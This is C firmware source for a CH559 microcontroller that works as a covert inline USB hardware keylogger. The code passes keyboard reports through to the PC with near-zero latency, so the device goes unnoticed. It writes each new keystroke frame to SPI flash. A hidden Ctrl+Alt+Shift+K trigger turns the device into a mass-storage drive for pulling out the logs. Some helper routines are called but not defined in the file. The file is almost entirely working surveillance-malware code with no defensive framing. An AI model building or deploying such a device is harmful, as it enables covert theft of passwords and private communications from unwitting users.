#include <stdint.h>
#include "CH559.h"

// SPI Flash Command Opcodes (W25Q128)
#define CMD_WRITE_ENABLE      0x06
#define CMD_PAGE_PROGRAM      0x02
#define CMD_READ_STATUS_1     0x05

// 8-Byte Standard USB HID Keyboard Report Buffers
volatile uint8_t usb_buffer[8];
uint8_t last_buffer[8] = {0};
uint32_t flash_pointer = 0x000000;

// Hardware SPI Byte Transfer
uint8_t SPI_Transfer(uint8_t data) {
    SPI0_DATA = data;
    while (!(SPI0_STAT & bS0_IF_BYTE));
    return SPI0_DATA;
}

// Write 8-Byte HID Packet to Non-Volatile SPI Flash
void Write_Flash_Raw_Packet(uint32_t addr, volatile uint8_t *buf) {
    P1_4 = 0; // Assert CS Low
    SPI_Transfer(CMD_WRITE_ENABLE);
    P1_4 = 1; // De-assert CS High
    
    P1_4 = 0;
    SPI_Transfer(CMD_PAGE_PROGRAM);
    SPI_Transfer((uint8_t)(addr >> 16));
    SPI_Transfer((uint8_t)(addr >> 8));
    SPI_Transfer((uint8_t)(addr));
    
    for (uint8_t i = 0; i < 8; i++) {
        SPI_Transfer(buf[i]);
    }
    P1_4 = 1;
    
    // Wait until internal flash write cycle completes
    P1_4 = 0;
    SPI_Transfer(CMD_READ_STATUS_1);
    while (SPI_Transfer(0xFF) & 0x01);
    P1_4 = 1;
}

// Compare current HID frame against previous frame to avoid duplicate logs
uint8_t Check_Payload_Changes(volatile uint8_t *curr, uint8_t *prev) {
    uint8_t has_keys = 0;
    uint8_t changed = 0;
    
    for (uint8_t i = 0; i < 8; i++) {
        if (curr[i] != prev[i]) {
            changed = 1;
        }
        if (i >= 2 && curr[i] != 0x00) {
            has_keys = 1;
        }
    }
    return (changed && has_keys);
}

void Update_Sync_State(volatile uint8_t *curr, uint8_t *prev) {
    for (uint8_t i = 0; i < 8; i++) {
        prev[i] = curr[i];
    }
}

void main() {
    // Enable external 12MHz crystal oscillator
    CLK_CFG = bCLK_FORCE_OSC | bCLK_OSC_EN;
    
    // Configure SPI0 Master Mode for W25Q128 Flash
    SPI0_CK_SE = 0x02;
    SPI0_CTRL = bS0_MOSI_OE | bS0_SCK_OE | bS0_MSTR_EN;
    P1_DIR |= (1 << 4);
    P1_4 = 1;
    
    // Initialize Dual USB 2.0 Engines (Host + Device)
    USB_Host_Init();
    USB_Device_Init();

    while (1) {
        if (Get_USB_Host_Packet(usb_buffer) == PACKET_READY) {
            
            // Forward packet immediately to host PC (near-zero latency)
            Send_USB_Device_Packet(usb_buffer);
            
            // Commit new keystroke frames to SPI Flash
            if (Check_Payload_Changes(usb_buffer, last_buffer)) {
                Write_Flash_Raw_Packet(flash_pointer, usb_buffer);
                flash_pointer += 8;
                Update_Sync_State(usb_buffer, last_buffer);
            }
        }
        
        // Check for hardware extraction macro (Ctrl + Alt + Shift + K)
        if (Detect_Extraction_Trigger(usb_buffer)) {
            Force_Mass_Storage_Morph();
        }
    }
}
